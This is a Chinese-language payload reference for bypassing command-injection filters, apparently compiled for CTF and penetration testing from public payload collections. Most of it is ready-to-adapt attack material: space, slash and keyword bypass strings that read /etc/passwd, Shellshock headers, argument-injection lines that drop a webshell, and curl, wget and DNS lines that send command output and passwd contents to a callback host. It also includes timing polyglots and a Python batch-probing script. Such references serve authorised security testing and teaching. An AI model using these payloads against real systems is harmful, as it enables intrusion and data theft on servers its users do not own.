---
id: rce-command-injection-filter-bypass
title: "命令注入过滤绕过：无空格、引号拼接、编码与外带回显变体表"
category: 01-Web
subcategory: rce
granularity: payload
summary: "命令注入过滤绕过、无空格变体与时间/DNS/HTTP 外带回显表。"
prerequisites:
  - "不可信输入进入 shell 字符串（system/exec/backticks/proc_open 字符串模式）或进入参数数组的选项位置。"
  - "已知或有能力探测目标 OS、shell、引号上下文与允许字符；Linux/POSIX shell 与 Windows cmd 的语法分开处理。"
  - "外带验证需要可接收 DNS/HTTP 回连的 OAST 资产；盲打需要可重复的基线响应时间。"
  - "使用授权靶场与自有回调域名，命令用 id/标记文件/唯一子域，避免写入持久化内容。"
reliability: medium
tags: [command-injection, rce, waf-bypass, ifs, no-space, letter-free, octal-quoting, oob, time-based, polyglot, shellshock, cve-2014-6271, bash, windows-cmd, powershell, php, nodejs]
sources:
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Command Injection/README.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/command-injection.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/linux-hardening/linux-basics/bypass-linux-restrictions/README.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/CVE Exploits/README.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

先判“入口上下文”，再选绕过族。注入点在双引号、单引号、无引号、`sh -c` 或 `execFile` 参数数组，语法完全不同：

| 过滤/上下文 | 判据与可试变体 | 关键前提 |
|---|---|---|
| 空格被删 | `${IFS}`、`{cat,/etc/passwd}`、`cat</etc/passwd`、`$'\x20'`、tab `%09` | `${IFS}` 紧邻命令名时会被并入词法，用 `${IFS}` 或 `{...}`；局部构造依赖 shell |
| `/`、`\` 被删 | `${HOME:0:1}` 取 `/`；`tr '!-0' '"-1'` 生成 `/`；`$'\x2f...'` | Bash 参数切片/tr 行为；`${HOME:0:1}` 在 HOME 以 `/` 开始时成立 |
| 字母被禁，数字和转义可用 | Bash ANSI-C 八进制命令词：`:;$'\151\144'` | Bash 支持 `$'...'`；命令分隔符可用；引号内作为数据参数时不触发命令词解析 |
| 字母与数字都被禁 | `$'\151\144'` 路径失效；只能依赖预置环境变量、通配符或 `$(<*)` 这类文件/命令词构造，按环境逐个验证 | 无通用“纯符号”任意命令；先确认过滤器是否真同时禁 `[A-Za-z0-9]`，别把“无字母”误当“全禁” |
| 命令关键字黑名单 | 引号/反斜杠拆字：`w'h'o'am'i`、`w"h"o"am"i`、`w\ho\am\i`、`wh``oami`；`$@`：`who$@ami`；`$()`：`who$(echo am)i` | shell 拼接发生在黑名单之后；Windows 用大小写与 `^` 转义 |
| 路径黑名单 | 通配符：`/???/??t /???/p??s??`；变量替换：`test=...;cat ${test//hhh\/hm/}` | 目标文件路径/glob 匹配结果可控；命令名本身也可能被通配符命中 |
| 参数注入 | 只允许附加参数时：`ssh -oProxyCommand="touch /tmp/x"`、`psql -o'|id>/tmp/x'`、`curl http://OAST/ -o shell.php` | 命令把用户串当参数而非 shell 拼接；需具体程序危险选项 |
| 命令分隔符被禁 | 换行 `%0a`、`&`、`&&`、`||`、`|`、反引号、`$()`、`$(...)` | 服务端是否拦截 URL 解码后的控制字符；`%0a` 在日志/解码链中是否保留 |
| Shellshock 场景（CVE-2014-6271） | Bash 环境函数前缀进入 CGI/HTTP 头：`User-Agent: () { :;}; <cmd>` | 旧 Bash 且该头进入环境；只是相关入口，不等同任意命令注入过滤器 |

盲打识别顺序：① 用 `;id`、`' ; id ; '`、`" ; id ; "`、`$(id)` 分别触发，看错误信息或回显；② 无回显时用 `sleep 5` 做基线对比；③ 时间差确认后再用唯一子域/HTTP 回连确认可执行；④ 最后才做文件读取与外带。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- **先过语法关，再过过滤关**：过滤器只看到提交字符串，shell 会在之后重新分词、展开变量和引号。payload 必须同时是“未闭合引号上下文的合法闭合”和“过滤后的可解析命令”。例如在 `ping -c 1 "<input>"` 中，先补 `"`，再放 `;`，末尾用 `#` 注释掉残余引号。
- **`$IFS` 的边界**：`${IFS}` 往往最稳；`$IFS` 在 `ls`/`wget` 等词边界会按实现产生不同分词结果，优先 `${IFS}` 或 `{cat,/etc/passwd}`。两者都是变量展开，不会在单引号内生效；字符串里同时有空格和 tab 时，IFS 展开可能产生多个分词。
- **引号/反斜杠**：引号必须在同一词内“拆开关键字”，不是添加可见空格。反斜杠可拆 ASCII 字母；`$@` 展开成空但打断关键字匹配；空命令替换 `$()` 也可拆词。它们在 `escapeshellarg()` 已正确包起来的**数据参数**里不生效，先判断隔离边界。
- **无字母数字是题面约束，不是万能技巧**：Bash 的 `$'\151\144'` 只绕字母黑名单，仍用数字；若数字也被删，能否打穿取决于已有环境变量、当前目录文件、通配符与回显。先验证过滤实际字符集；只把“字母被删”误判成“字母数字全删”是最常见的路线错误。
- **盲打必须选对通道**：进程不回显时，时间盲注看 `sleep` 是否到达；DNS 看唯一标签是否解析；HTTP 看 OAST 请求。内网无出网时 DNS/HTTP 会失败，此时改用延时或写响应可读文件/静态目录（需可写且可访问）。
- **Windows 与 POSIX 分开**：Windows cmd 大小写不敏感（`wHoAmi`）、`^` 可转义字符（`@^p^o^w^e^r^shell`）、环境变量切片是 `%VAR:~start,length%`；`%0A`、`${IFS}`、`$'\x20'` 的风格按 cmd/PowerShell 实际解释器切换。
- **外带编码约定**：DNS 标签长度≤63、总名长度≤253，二进制/换行先 base64/hex 或逐字符；HTTP 查询参数要 URL 编码。命令里的 `&`、`;` 必须先放进引号或 `$()`，否则会在本地 shell 先被解析。
- **成功的硬证据**：命令输出在响应中出现；或 OAST 收到含预期标记的请求；或时间盲注差值稳定≥基线+4~5 秒且重复；或写入的临时文件可由独立 GET 读回。仅凭 500 错误或“响应变长”判成功容易误报。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

### 1) 先定上下文：分隔、引号与命令替换

```text
;id
&&id
||id
|id
`id`
$(id)
';id;#
";id;#
);id;#
%0aid%0a
$IFS
```

```http
POST /ping HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

ip=127.0.0.1%3Bid
```

### 2) 无空格、无斜杠与编码构造

```bash
# 空格被拦：${IFS} / 花括号展开 / 重定向 / Bash ANSI-C / tab
cat${IFS}/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
X=$'uname\x20-a'&&$X
;ls%09-al%09/home
ping%CommonProgramFiles:~10,-18%127.0.0.1

# 斜杠与反斜杠被拦：参数切片或 tr 构造 "/"
cat ${HOME:0:1}etc${HOME:0:1}passwd
cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd

# hex/八进制路径与命令词（Bash）
echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"
cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`
abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat "$abc"
:;$'\151\144'

# 字母数字都被禁时的环境化变体：把当前目录首个可读文件内容当命令词
# 依赖 cwd 中存在目标文件且错误信息会回显；只作文件读取探针，不是通用执行器
$(<*)
```

### 3) 关键字黑名单拆词、通配符与参数注入

```bash
w'h'o'am'i
wh""oami
w\ho\am\i
wh``oami
who$@ami
who$()ami
who$(echo am)i
/???/??t /???/p??s??
{,/?s?/?i?/c?t,/e??/p??s??,}

# 参数/选项注入（没有 shell 元字符也可能触发）
ssh -oProxyCommand="touch /tmp/arg-proof" user@host
psql -o'|id>/tmp/psql-proof'
curl http://OAST/ -o webshell.php
```

```bash
# Windows cmd / PowerShell 常见痕迹
wHoAmi
@^p^o^w^e^r^shell C:\*\*32\c*?c.e?e
powershell C:\*\*2\n??e*d.*?
ping%CommonProgramFiles:~10,-18%127.0.0.1
```

### 4) 时间盲注、DNS/HTTP 外带与回显文件

```bash
# 时间盲注：先测正常响应，再注入；每次只改变一个字符条件
time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi

# HTTP 回带（GNU 环境；BusyBox 下 base64/tr 参数按目标裁剪）
curl -s "http://OAST/?d=$(id|base64|tr -d '\n')"
curl -s "http://OAST/?d=$(cat${IFS}/etc/passwd|base64|tr -d '\n')"
wget -qO- "http://OAST/?d=$(uname -a|base64|tr -d '\n')" >/dev/null

# DNS 回带：逐字符/逐目录项；OAST 域名要替换成自有资产
for i in $(ls /); do host "$i.UNIQUE.OAST"; done

# 有可写、可公开访问的静态目录时写到文件再 GET（先确认路径可写）
id > /var/www/html/.probe-unique.txt
```

### 5) 引号安全的多上下文 polyglot

```bash
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
```

```python
# 批量探测入口：把 CMD 换成 sleep/回连，逐 payload 记录状态码、耗时、响应哈希
import hashlib, time, requests
TARGET = "http://TARGET/ping"
PARAM = "ip"
payloads = ["127.0.0.1;id", "127.0.0.1${IFS};id", "127.0.0.1%0aid", "127.0.0.1$(id)"]
for p in payloads:
    t = time.time()
    r = requests.get(TARGET, params={PARAM: p}, timeout=15)
    print(round(time.time() - t, 2), r.status_code, hashlib.sha1(r.content).hexdigest()[:10], p)
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| 所有 payload 原样输出或 400 | 参数进入的是参数数组/已正确转义的字符串，未经过 shell；或引号上下文未闭合 | 先用无元字符输入建立基线；按响应错误判断上下文，补 `'`/`"`/`)`；改测参数注入或 SSTI/模板 sink |
| `${IFS}` 注入后命令名被拼坏 | `$IFS` 与相邻字符构成变量名；周围已无分词边界 | 用 `${IFS}`、`${IFS}` 花括号、`$'\x20'`、tab 或 `{cat,/etc/passwd}`；本地用同一 shell 跑一遍再发 |
| 时间盲注有延迟但字符判断恒假 | 命令未执行，只是 WAF/连接超时；比较方式写错；目标无 `cut`/`sleep` | 先用固定 `sleep 5` 验证通道；换成 `busybox sleep`/`perl` 等可用命令；每字符重复测并扣基线 |
| 外带收不到回调 | 目标无 DNS/外网；base64/tr 命令不存在；url 中 `&` 被本地 shell 提前分词 | 用 `$(...)` 和引号包住整段；先发固定 URL 探针；检查 OAST 域白名单；无网改时间盲注或静态目录回显 |
| 无字母数字 payload 全部无效 | 过滤器确实同时禁 `[A-Za-z0-9]`，而当前环境没有可利用的环境变量/通配符/文件 | 回看过滤正则是否只禁某一类；先在授权靶场枚举 `$PATH`、`SHELL`、当前目录；把“无字母”与“无字母数字”分开设计 |
| Windows 上转义符全部消失 | 输入经过多层 URL/JSON/批处理解码，`^`/`%` 提前被消费 | 从输入到 cmd 逐层数解码次数；改用 PowerShell 字符串拼接或环境变量切片，不混用 Bash 语法 |
